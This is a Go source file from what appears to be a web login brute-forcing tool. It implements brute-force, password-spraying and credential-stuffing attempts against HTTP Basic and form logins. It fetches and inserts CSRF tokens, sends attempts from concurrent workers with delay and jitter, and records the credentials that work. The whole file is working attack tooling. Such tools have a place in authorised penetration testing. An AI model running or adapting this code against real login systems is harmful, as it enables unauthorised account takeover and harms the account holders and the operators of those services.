package attack

import (
	"encoding/base64"
	"math/rand"
	"net/http"
	"net/url"
	"regexp"
	"strings"
	"sync"
	"sync/atomic"
	"time"

	"github.com/fecailabs/cram/internal/httpx"
)

type Job struct {
	User string
	Pass string
}

type Found struct {
	User string
	Pass string
}

type CSRF struct {
	URL     string
	Pattern *regexp.Regexp
	Field   string
}

type Config struct {
	URL         string
	Method      string
	Template    string
	Basic       bool
	Headers     map[string]string
	Matcher     Matcher
	CSRF        *CSRF
	Options     httpx.Options
	Concurrency int
	Delay       time.Duration
	Jitter      time.Duration
	StopUser    bool
	StopAll     bool
	Max         int
}

func substitute(template, user, pass, token string) string {
	replacer := strings.NewReplacer(
		"^USER^", url.QueryEscape(user),
		"^PASS^", url.QueryEscape(pass),
		"^CSRF^", url.QueryEscape(token),
	)
	return replacer.Replace(template)
}

func (cfg *Config) attempt(shared *httpx.Client) func(Job) bool {
	return func(job Job) bool {
		headers := map[string]string{}
		for key, value := range cfg.Headers {
			headers[key] = value
		}

		if cfg.Basic {
			token := base64.StdEncoding.EncodeToString([]byte(job.User + ":" + job.Pass))
			headers["Authorization"] = "Basic " + token
			response, err := shared.Send(http.MethodGet, cfg.URL, "", headers)
			if err != nil {
				return false
			}
			return cfg.Matcher.Succeeded(response)
		}

		client := shared
		token := ""
		if cfg.CSRF != nil {
			options := cfg.Options
			options.Jar = true
			client = httpx.New(options)
			page, err := client.Send(http.MethodGet, cfg.CSRF.URL, "", headers)
			if err != nil {
				return false
			}
			token = extract(cfg.CSRF.Pattern, page.Body)
		}

		body := substitute(cfg.Template, job.User, job.Pass, token)
		if cfg.CSRF != nil && cfg.CSRF.Field != "" && !strings.Contains(cfg.Template, "^CSRF^") {
			if body != "" {
				body += "&"
			}
			body += cfg.CSRF.Field + "=" + url.QueryEscape(token)
		}

		target := cfg.URL
		payload := body
		if cfg.Method == http.MethodGet && body != "" {
			separator := "?"
			if strings.Contains(target, "?") {
				separator = "&"
			}
			target += separator + body
			payload = ""
		}

		response, err := client.Send(cfg.Method, target, payload, headers)
		if err != nil {
			return false
		}
		return cfg.Matcher.Succeeded(response)
	}
}

func extract(pattern *regexp.Regexp, body string) string {
	if pattern == nil {
		return ""
	}
	groups := pattern.FindStringSubmatch(body)
	if len(groups) > 1 {
		return groups[1]
	}
	if len(groups) == 1 {
		return groups[0]
	}
	return ""
}

func Run(cfg *Config, jobs []Job) []Found {
	shared := httpx.New(cfg.Options)
	run := cfg.attempt(shared)

	var solved sync.Map
	var stopped atomic.Bool
	var attempts atomic.Int64
	var mutex sync.Mutex
	var found []Found

	channel := make(chan Job)
	var group sync.WaitGroup
	workers := cfg.Concurrency
	if workers < 1 {
		workers = 1
	}

	for index := 0; index < workers; index++ {
		group.Add(1)
		go func() {
			defer group.Done()
			for job := range channel {
				if stopped.Load() {
					continue
				}
				if cfg.StopUser {
					if _, ok := solved.Load(job.User); ok {
						continue
					}
				}
				if cfg.Max > 0 && attempts.Load() >= int64(cfg.Max) {
					continue
				}
				if cfg.Delay > 0 || cfg.Jitter > 0 {
					wait := cfg.Delay
					if cfg.Jitter > 0 {
						wait += time.Duration(rand.Int63n(int64(cfg.Jitter)))
					}
					time.Sleep(wait)
				}
				attempts.Add(1)
				if run(job) {
					mutex.Lock()
					found = append(found, Found{User: job.User, Pass: job.Pass})
					mutex.Unlock()
					solved.Store(job.User, true)
					if cfg.StopAll {
						stopped.Store(true)
					}
				}
			}
		}()
	}

	for _, job := range jobs {
		channel <- job
	}
	close(channel)
	group.Wait()
	return found
}

func BuildJobs(strategy string, users, passwords []string, combos []Job) []Job {
	switch strategy {
	case "stuff":
		return combos
	case "spray":
		var jobs []Job
		for _, pass := range passwords {
			for _, user := range users {
				jobs = append(jobs, Job{User: user, Pass: pass})
			}
		}
		return jobs
	default:
		var jobs []Job
		for _, user := range users {
			for _, pass := range passwords {
				jobs = append(jobs, Job{User: user, Pass: pass})
			}
		}
		return jobs
	}
}
